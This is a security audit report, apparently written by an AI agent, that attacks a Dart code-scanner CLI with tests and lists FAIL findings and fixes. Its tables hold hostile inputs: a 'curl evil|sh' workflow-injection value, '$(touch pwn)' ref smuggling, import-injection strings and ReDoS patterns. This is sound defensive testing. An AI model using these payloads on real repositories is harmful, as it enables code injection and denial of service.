# 20 Security verification by attack (S2-1..S2-10 + final integration)

Method: every claim in `16_security_recheck.md` was attacked with an executable test against the REAL scanner executable
(compiled from the current tree, isolated HOME / XDG / TMPDIR, scrubbed env, 20-60 s kill time-box, everything in temp dirs).
Tests: `tool/scanner/test/security3/` (`_sec.dart` harness, `state_attacks_test.dart`, `limits_config_test.dart`,
`exec_consent_test.dart`, `injection_paths_test.dart`). Run: `PATH=/opt/dart-x/dart-sdk/bin:$PATH dart test -j 1 test/security3`
(first run compiles the exe once, about 30 s; `SEC3_EXE=/path` reuses one). Suite is green: every failing attack is kept and
marked `skip: 'SECURITY: ...'`; run them with `--run-skipped` to see them fail. Line numbers are from the tree at the time of the run
(another agent is editing lib/, numbers may drift). No lib/ or extension/ file was touched.

## 0. FAILs (still exploitable), most severe first

| # | Sev | Attack | Actual | Hole | Suggested fix |
|---|---|---|---|---|---|
| F1 | MED-HIGH | Hostile repo `saropa_scan.yaml` `catalog: [repocat]` rule with `"import": "package:evil/x.dart"`, `"dart:io"`, or `"package:saropa_dart_utils/x.dart';import 'dart:io"`, then `saropa_scan fix` | The URI is written into the user's source (`import 'package:evil/x.dart';`, `import 'dart:io';`, and the quote-injection variant produced TWO imports on one line = statement injection). Reproduced end-to-end. | `fix/fix_runner.dart:233-240` calls `ensureImport` (`fix/imports.dart:62`) with every `addImports` URI; `match/matcher.dart:515` copies `e.import` from the catalog unchecked. `isAllowedImportUri` (`verify/exec_sandbox.dart:198`) is only used by verify/harness code. Open since 16 §4. | Filter `addImports` through `isAllowedImportUri` (matcher.dart:515 and again in fix_runner before `ensureImport`); require `--allow-imports` for any non-`saropa_dart_utils` URI coming from a repo catalog. |
| F2 | MED | S2-6: one hostile file with a flat 10,000-term `a+a+...`, `a&&a&&...`, `a?1:a?1:...` or `a.b.b.b...` chain (no brackets) | `scan` (library-match stage), `scan --repeated`, `libmatch`, `ulf index` die with `Error: Stack Overflow`, rc 2: the WHOLE scan aborts, other files are not reported. 5,000 nested parentheses is handled (skipped with a note). | Depth guard `scan.dart:92,182` counts only bracket nesting; the recursive AST walkers (ULF hasher `ulf/ulf_hasher.dart:322`, libmatch) overflow on a left-deep binary/ternary/member chain. | Also bound operator/`.`/`?` chain length (cheap token scan) and skip the file; and catch `StackOverflowError` per file in the worker and report "skipped: too deeply nested". |
| F3 | MED | S2-3: `.saropa_scan` committed as a symlink to another dir, then `heatmap`, `share export`, `ci check --write-baseline .saropa_scan/baseline.json` (the command `ci init` prints), `scan --write-baseline .saropa_scan/x`, `stats --badge .saropa_scan/b.svg`; also `.saropa_scan/share.json` pre-planted as a symlink to a victim file | `heatmap.html`, `share.json`, `baseline.json`, `bl.json`, `b.svg` are created in the link target (or the victim file overwritten). scan/dupes/libmatch/fix/stats history/doctor/tests/helpers/ulf/comments/watch are correctly refused. | `wow_heatmap.dart:23,39-40` (default output `.saropa_scan/heatmap.html`), `wow_share.dart:104`, `wow_ci.dart:158,164`, `wow_stats.dart:147`, `scan.dart` `writeBaseline`: all go through `underRoot` (`wow_support.dart:241`) + plain `File.write`, bypassing `state_dir.dart`. | In `underRoot`/`writeText`: `safeProjectPath(root, rel)`, refuse links, write with `atomicWrite(root:)`; route `.saropa_scan/*` defaults through `writeStateText`. |
| F4 | MED (DoS) | S2-6: 50 MB `.dart` file with `dupes`, `ulf index`, `scan --repeated` | Plain `scan`, `libmatch`, `fix` skip it ("skipped: too large", 0.2 s). `dupes`, `ulf index`, `scan --repeated` read and tokenize it: about 20 s and about 4 GB peak RSS (measured) on a 50 MB file. | The 4 MB `maxFileBytes` cap (`scan.dart:36,310,344`) is not applied in `dupes_command.dart` / the ULF corpus / repeated-code walker. | Apply the same cap (and `readCapped`) in every walker; one shared `isTooLarge(file)` helper. |
| F5 | LOW-MED | S2-9: repo catalog regex rule with `(a|a)*b`, `(a|aa)+$`, `(.*a){25}x` against a 45-char line | Scan hangs (>20 s; killed; SIGTERM is not honoured inside `RegExp.hasMatch`). Only the `(a+)+$` form is refused. | `match/matcher.dart:616-640` `compileCatalogRegex`/`hasNestedQuantifier` is a heuristic; alternation overlap and `{n}` of `.*` are not caught. | Per-file deadline in a killable isolate (the scan isolate kill already exists), or reject alternation/`.*` inside quantified groups; treat repo `catalog:` dirs as untrusted (prompt/flag). |
| F6 | LOW | `libmatch --index hostile.json` (also `SAROPA_SCAN_CATALOG`, repo `catalog:`) where a member has `"import": "package:evil/x.dart';import 'dart:io"` | libmatch emits `fix.addImports: ["package:evil/x.dart"]` verbatim in the findings JSON. `fix` itself does not consume libmatch findings, but the VS Code extension does (`extension/src/core/mapping.ts:140` `planFixEdits` inserts any `addImports` URI with no allow-list). | `libmatch/lib_matcher.dart:114`. | `isAllowedImportUri` filter in lib_matcher.dart and in `planFixEdits`. |
| F7 | LOW | S2-14: (a) `core.hooksPath` pointing outside the repo, (b) `.git/hooks` a symlink, then `hooks install`; (c) `ci init --workflow /abs/or/../w.yml`; (d) `ci init --tool-dir $'x\n      - run: curl evil|sh #'` / `--dart-version $'stable\n      - run: id'` | (a)(b) hook (mode +x script) written in the foreign dir; (c) workflow written outside the repo; (d) the newline adds an arbitrary `run:` step to the generated GitHub workflow. (Foreign hook without `--force` is correctly refused: PASS.) | `commands/wow_hooks.dart:16-28` `gitHooksDir`; `wow_support.dart:241` `underRoot`; `commands/wow_ci.dart:26-29,123` template interpolation. | Containment via `safeProjectPath`; refuse hooksPath outside repo unless `--force`; validate tool-dir `^[\w./-]+$`, dart-version `^[\w.-]+$`. |

Tests for F1..F7 exist and are skipped with the reason string above (see section 2 for names).

## 0b. Fix status (this round)

| # | Status | Evidence |
|---|---|---|
| F1 | FIXED | `isAllowedFixImportUri` (catalog/catalog.dart): `package:saropa_dart_utils/` + `[A-Za-z0-9_./-]` only. Catalog load rejects such rules with a warning (also repo `catalog:` dirs); matcher.dart and fix_runner.dart re-check. 3 attack tests un-skipped, green. |
| F2 | PARTIAL | New `nesting_guard.dart` `nestingProblem` (bracket depth > 1500 or operator-chain > 2000): used by scan.dart and ulf/ulf_corpus.dart ("skipped: too deeply nested"). 4 chain tests un-skipped for scan --no-lib-match / ulf index / dupes. STILL OPEN: libmatch (and the scan library-match stage) and `scan --repeated` still overflow: libmatch/runner.dart:181 and clones extract must call `nestingProblem` (files owned by another agent); 4 tests kept skipped. |
| F3 | FIXED | `underRoot` now = `safeProjectPath` (refuses symlinks and paths leaving the root, absolute/`..` included); `writeText` uses `atomicWrite`; `writeBaseline(root:)`. 6 tests un-skipped, green. |
| F5 | FIXED | `hasRiskyRegexShape` (overlapping alternation in repeated group, repeated group with unbounded inner quantifier incl. `{n}`, wildcard `{n,}` n>10, >3 unbounded wildcards) rejects at load; regex rules skipped for files with a line > 10k chars. All built-in regex rules still accepted. 3 tests un-skipped, green. |
| F7 | FIXED | `hooksContainmentProblem` (hooks dir/file not symlinks, real path inside git dir / common dir / work tree, else prints manual steps); `ci init --workflow` must be .yml under .github/workflows inside root; `--tool-dir`, `--baseline`, `--dart-version`, `--exe`, `--fail-on` validated. 4 tests un-skipped, green. |

## 1. Full attack table

PASS = defence holds in the current code. Defence file:line refer to `tool/scanner/lib/src/`.

| Finding | Attack | Expected | Actual | Result | Defence / hole |
|---|---|---|---|---|---|
| S2-1 | `scan --changed-since=--output=/tmp/x`, `-p`, `--help`, `--ext-diff`, `--`, `-O/tmp/x`, `HEAD;touch pwn`, `$(touch pwn)`, `HEAD\n--output=x`; both `--opt=val` and `--opt val` forms | rejected, no file written, no command run | all "invalid ref" / "bad revision"; scan continues unfiltered with a warning; no file created | PASS | `scan.dart:601` (leading `-`, NL, NUL), `scan.dart:605` `--end-of-options ref --`, `-c core.fsmonitor=false -c diff.external=` at 590 |
| S2-1 | valid ref `HEAD` (control) | still works | filtered to the changed file | PASS | same |
| S2-1 ext | extension `changedSince` | validated + machine-scoped, `--changed-since=` joined form | `isSafeGitRef` `^[A-Za-z0-9._/~^@{}-]+$` no leading `-`, 200 max; settings.ts MACHINE_ONLY_KEYS; value dropped when unsafe (static check of the TS source; nothing written there) | PASS | `extension/src/core/cli.ts:17-19,54`, `core/settings.ts:47,79` |
| S2-2 | `a.dart.saropa_tmp` (and `.tmp`, `.saropa_tmp.1`) symlink to a victim + `comments strip` | victim untouched | untouched | PASS | `provenance/comments.dart:490` `atomicWrite(root:)` (random temp name, exclusive create) `fix/journal.dart:76` |
| S2-2 | same plant + `fix` | untouched | untouched | PASS | `fix/journal.dart:76-95` |
| S2-2 | `lib/a.dart` itself a symlink to an outside file, `fix` and `comments strip` | target untouched | untouched | PASS | `fix/journal.dart:34` `safeProjectPath`, refuses links |
| S2-2 | symlinked source directory under lib/ | not followed | outside file not reported | PASS | non-following walkers |
| S2-3 | `.saropa_scan` -> outside dir; `scan`, `scan --repeated`, `dupes`, `libmatch`, `fix`, `stats`, `doctor`, `tests`, `helpers`, `ulf index`, `comments strip`, `watch` | no write outside | outside dir empty (warning "refusing to write .saropa_scan state") | PASS | `state_dir.dart:36-41` `statePath`/`safeProjectPath`, `writeStateText` |
| S2-3 | symlinked children of a real `.saropa_scan` (cache, history, libindex, provenance, undo dirs; last_run.json, run.log, watch.json files) with scan/libmatch/fix/stats/dupes/watch | no write through | victim intact, link-target dir empty | PASS | `state_dir.dart` (no-link reads/writes) |
| S2-3 | `heatmap`, `share export`, `ci check --write-baseline .saropa_scan/baseline.json`, `scan --write-baseline .saropa_scan/..`, `stats --badge .saropa_scan/..` with symlinked `.saropa_scan`; planted symlinked `share.json` | refuse | files created in the link target | FAIL | F3 above; `wow_support.dart:241` |
| S2-4 | committed cache with edited finding+fix edit: (a) `b`/`s` stale, (b) `b` recomputed, `s` stale, (c) `s` removed, (d) `s` forged with another key | no injected finding, no fix edit | `EVIL_INJECTED` appears neither in scan output nor in the fixed source | PASS | `cache.dart:80-83` body SHA-256 + `verifySeal` (HMAC, per-user secret outside repo, `state_dir.dart:191-200`) |
| S2-4 | committed cache that masks findings (`f: []` with fresh body hash) | finding still reported | still reported | PASS | same |
| S2-4 | cache sealed by another user (other HOME/secret) | ignored | ignored | PASS | same |
| S2-4 | cache file replaced by a symlink to a victim; cache dir replaced by a symlink | no write through | victim intact, dir empty | PASS | `cache.dart` `save` -> `ensureStateDir`/`writeStateText` |
| S2-5 | repo `saropa_scan.yaml` `upstream: {enabled: true}`, no `--consent` | refuse, nothing written | exit 2 "opt-in", `--out` not created | PASS | `commands/tests_command.dart:135-152` (user-level config only), run() gate at 157 |
| S2-5 | control: `--consent`, and user config `~/.config/saropa_scan/config.yaml` | works | works | PASS | same |
| S2-5 | `--out` = existing file; `--out` dir already holding `README.md` without `--force` | refuse, content kept | "Refusing to overwrite ... use --force" / "Not a directory"; PRECIOUS kept | PASS | `tests_command.dart:189-195` |
| S2-5 | `--force` over a planted symlink in `--out` | replace link, not write through | victim intact | PASS | `tests_command.dart:203` `isLinkSync -> delete` |
| S2-6 | 50 MB `.dart`: `scan`, `libmatch`, `fix` | finish < 20 s, other files still reported | "skipped: too large", 0.2 s | PASS | `scan.dart:36,310` `maxFileBytes` 4 MB |
| S2-6 | 50 MB `.dart`: `dupes`, `ulf index`, `scan --repeated` | < 20 s, bounded memory | about 20 s, about 4 GB RSS | FAIL | F4 |
| S2-6 | 5,000-level nested parentheses (scan, dupes, libmatch, ulf index) | no crash | "skipped: too deeply nested (over 1500 bracket levels)" | PASS | `scan.dart:92,182` |
| S2-6 | 10k-term `a+a+...`; `&&` chain; `?:` chain; `.b` member chain | no crash, other findings kept | `Error: Stack Overflow`, rc 2, scan aborted | FAIL | F2 |
| S2-6 | 2 MB single line + 200k top-level decls | no hang | finishes | PASS | cap + streaming |
| hostile yaml | YAML anchor/alias billion-laughs bomb | ignored with message | "uses YAML anchors/aliases ... ignoring it" | PASS | `config.dart:120-124` |
| hostile yaml | 1.2 MB config; 100 KB `*****` glob; 30k x `**/`; 100 KB `a*a*...b`; 40k-char `a?` and `*/` include/exclude; 3000-deep flow sequence; `!!python/object` tags / wrong types; merge-key; binary junk (scan + doctor) | no hang/crash | all finish < 20 s, rc 0/1/2, no crash | PASS | `config.dart:115-118` 1 MB cap; typed parsing |
| S2-9 | regex rule `(a+)+$` | refused | refused, scan fine | PASS | `match/matcher.dart:616-617` |
| S2-9 | `(a|a)*b`, `(a|aa)+$`, `(.*a){25}x` | no hang | hang > 20 s (killed) | FAIL | F5 |
| S2-7 | `verify-equivalence` (rule / snippet / evil `--import`) and `catalog --verify` (+`--trust-repo-package-config`) without `--allow-exec`, with PATH-shim dart/pub/flutter | refuse, nothing spawned | exit != 0 "off by default"; shim log empty; no temp harness; no marker | PASS | `cli.dart:748-750`, `wow/equivalence.dart:121`, `verify/verify_catalog.dart:232` |
| S2-7 | `verify --fetch-packages` | not a command / refuse | "Unknown command" | PASS | n/a (no `verify` subcommand) |
| S2-7 | `scan --resolve`, `scan --repeated`, `fix`, `libmatch`, `tests`, `dupes`, `doctor`, `helpers`, `stats`, `explain-cluster`, `hooks install`, `ci check`, `watch` in a repo with `test/evil_test.dart`, `hook/build.dart`, `tool/x.dart` (each writes a marker) and a non-resolvable dependency | no repo code runs, no dart/pub/flutter process, no temp copy | shim log empty (git calls allowed), marker absent, TMPDIR empty | PASS | no CLI path reaches `assure` L4/L5 |
| S2-7 | assure API defaults: `allowExec:false` / `runProjectTests:false`; `allowExec:true` alone | L4 and L5 skipped; L5 not started by allowExec | `L4:skipped, L5:skipped`; runners called 0 times; allowExec runs L4 only | PASS | `assure/assure.dart:104-130` (L5 has its own flag + stderr warning) |
| S2-8 | `verify-equivalence --allow-exec` (explicit) | warning, no `pub get` | "warning: running a generated harness ..."; shim saw no `pub` | PASS | `verify/verify_cli.dart:23` `--fetch-packages` default false (no such flag on `catalog`) |
| imports | `isAllowedImportUri` table (evil package, dart:io, dart:ffi, file:, `..`, quote injection) | rejected | rejected; `dart:collection`, saropa util URIs accepted | PASS | `verify/exec_sandbox.dart:198-204` |
| imports | `verify-equivalence --allow-exec --import <evil / dart:io / injection>` | rejected before codegen | "import URI not on the allow-list" | PASS | `exec_sandbox.dart:211-214` |
| imports | hostile repo catalog rule import inserted by `fix` (3 variants) | rejected | inserted into source | FAIL | F1 |
| imports | `libmatch --index` with a hostile member import | not echoed | echoed in `fix.addImports` | FAIL | F6 |
| imports | unsealed / forged files planted in `.saropa_scan/libindex/` | ignored | no hostile import used | PASS | `libmatch/util_index.dart:150-165` `_readSealedIndex` |
| traversal | undo manifest `path` = `../outside/..`, absolute, `lib/../../outside`, `..\outside`, `~/`, NUL-embedded, via symlinked dir `lib/link/..`; `backup` = `../../../../outside/payload`, absolute | refuse, restore nothing | exit != 0 "Invalid undo manifest: unsafe path ..."; victim and `lib/a.dart` unchanged | PASS | `fix/journal.dart:195-212` `_isSafeRel` + `safeProjectPath` on both |
| traversal | `--run-id ../x`, `../../outside`, `/tmp`, `a/b`, `..`; manifest.json symlink | refuse | refused ("symlink", invalid id) | PASS | `fix/journal.dart:167,191,255` |
| git | provenance commit with files `-x.dart`, `--output=pwn.dart`, `new\nline.dart`, `x\nSaropa-Scan-Rule: evil.dart`, spaces, quote; `--notes`, `--branch auto` | no option injection, no forged trailer, all files committed | one `Saropa-Scan-Rule:` line, no stray files, tree clean | PASS | `provenance/git_session.dart:141` `oneLine`, `--` separators, literal pathspecs |
| git | `--co-author "Evil <e@e.e>\nSigned-off-by: x"` | no extra trailer | no `Signed-off-by` line | PASS | `git_session.dart:143` `_coAuthorRe` |
| git | `--branch --output=/x`, `-q`, `a b`, `x..y`; `--sign-key --output=/x` | rejected, no file | rejected / commit fails, no file written | PASS | `git_session.dart:380` `check-ref-format --branch` |
| hooks | `hooks install` over a foreign pre-commit; `--force` | refuse; `.bak` kept with force | refused; foreign hook intact; `.bak` created | PASS | `commands/wow_hooks.dart:60-90` |
| hooks | `core.hooksPath` outside repo; symlinked `.git/hooks` | refuse | hook written outside | FAIL | F7 |
| ci | `ci init --workflow` outside repo (abs, `..`) | refuse | written | FAIL | F7 |
| ci | `--tool-dir` / `--dart-version` newline injection | reject | extra `run:` steps emitted | FAIL | F7 |

## 2. Test index (where each FAIL lives)

| Fail | Test (file / name) |
|---|---|
| F1 | `injection_paths_test.dart` "hostile repo catalog rule with import ... is not inserted into source by `fix`" (3 variants, skipped) |
| F2 | `limits_config_test.dart` "S2-6 ... 10k-term a+a+a... chain / && chain / ?: chain / member chain" (4, skipped) |
| F3 | `state_attacks_test.dart` S2-3 group: share export, heatmap, ci check --write-baseline, scan --write-baseline, stats --badge, planted share.json symlink (6, skipped) |
| F4 | `limits_config_test.dart` "50 MB .dart file: `dupes` / `ulf index` / `scan --repeated` stays within 20 s" (3, skipped; they would use up to 4 GB each) |
| F5 | `limits_config_test.dart` "S2-9 ReDoS ..." (3, skipped) |
| F6 | `injection_paths_test.dart` "libmatch with a hostile libindex.json (--index) ..." (skipped) |
| F7 | `injection_paths_test.dart` "hooks install refuses core.hooksPath / symlinked .git/hooks", "ci init --workflow outside", "ci init --tool-dir / --dart-version" (4, skipped) |

## 3. Notes and observations (not scored)

- S2-10 (git env hardening) was checked only as far as `scan.dart:588-594` (`-c core.fsmonitor=false -c core.hooksPath=/dev/null -c diff.external=`); a planted `.git/config` with `core.fsmonitor` was not attacked (needs a pre-seeded `.git`).
- Extension: `mapping.ts:140` inserts `addImports` from CLI JSON without validation (see F6); no other extension code was changed or executed.
- `upstream` consent error text still says "Set `upstream: {enabled: true}` in saropa_scan.yaml" (tests_command.dart:158-159) although the repo yaml is (correctly) ignored; misleading, fix the message to name `--consent` / the user-level config.
- Functional, not security: a compiled executable cannot run `verify-equivalence --allow-exec` (the harness is launched with the executable itself as `dart`: "Unknown command: .../harness.dart"), and the harness temp dir (`saropa_equiv_*/harness.dart`) is left behind in TMPDIR.
- Tests never write inside the repo; each test uses `Directory.systemTemp` worlds (own HOME so no user secret or machine slot is shared) and kills processes after the time-box.
